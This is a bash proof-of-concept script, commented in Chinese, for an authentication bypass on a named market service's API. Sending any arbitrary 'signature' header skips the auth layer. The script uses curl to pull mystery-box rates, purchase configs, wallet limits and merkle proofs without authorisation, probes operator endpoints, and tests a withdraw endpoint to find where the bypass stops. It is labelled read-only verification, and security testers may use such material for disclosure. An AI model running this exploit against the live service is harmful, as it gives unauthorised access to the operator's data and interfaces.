#!/usr/bin/env bash
# SLG Market Services（marketronin.*）任意 signature 头鉴权绕过 —— 只读验证脚本
# 用法: BASE=marketronin.lastodyssey.io bash marketronin_signature_bypass.sh
set -u
BASE="${BASE:-marketronin.lastodyssey.io}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
C="curl -sS --noproxy '*' -m 15 -H 'User-Agent: $UA'"

echo "=== 0) 阴性对照：不带任何认证头，应被认证层拦下 ==="
$C "https://$BASE/market/boxes"; echo

echo "=== 1) 仅带任意 signature 头：应返回 code=0000 ==="
$C "https://$BASE/market/boxes" -H 'signature: x'; echo

echo "=== 2) 未授权收割：盲盒费率 / 限购阈值 ==="
$C "https://$BASE/market/box/rate?mystery_box_id=1" -H 'signature: x'; echo

echo "=== 3) 未授权收割：购买配置 / wallet_limit / merkle_proof ==="
$C "https://$BASE/market/box/buy/1" -H 'signature: x'; echo

echo "=== 4) 运营接口：越过认证层，仅剩角色判断（1002 invalid operator for <空 address>）==="
for p in /business/whiteList /business/kol /business/merkleTree; do
  echo "-- $p"
  $C "https://$BASE$p" -H 'signature: x'; echo
done

echo "=== 5) 边界：带 address 时签名被真正校验（证明不能冒用他人地址/提现）==="
$C -X POST "https://$BASE/wallet/account/withdraw" \
   -H 'signature: x' -H 'Content-Type: application/json' \
   -d '{"token":"0x0000000000000000000000000000000000000000","value":"0","character":"0","address":"0x0000000000000000000000000000000000000000"}'; echo

# 判定口径
#  - 步骤 0 得到 1001 parse address fail,token invalid  = 基线（认证层在位）
#  - 步骤 1 得到 0000 Success                            = 绕过成立
#  - 步骤 5 得到 1006 invalid signature                  = 绕过边界，不可直接冒用地址提现
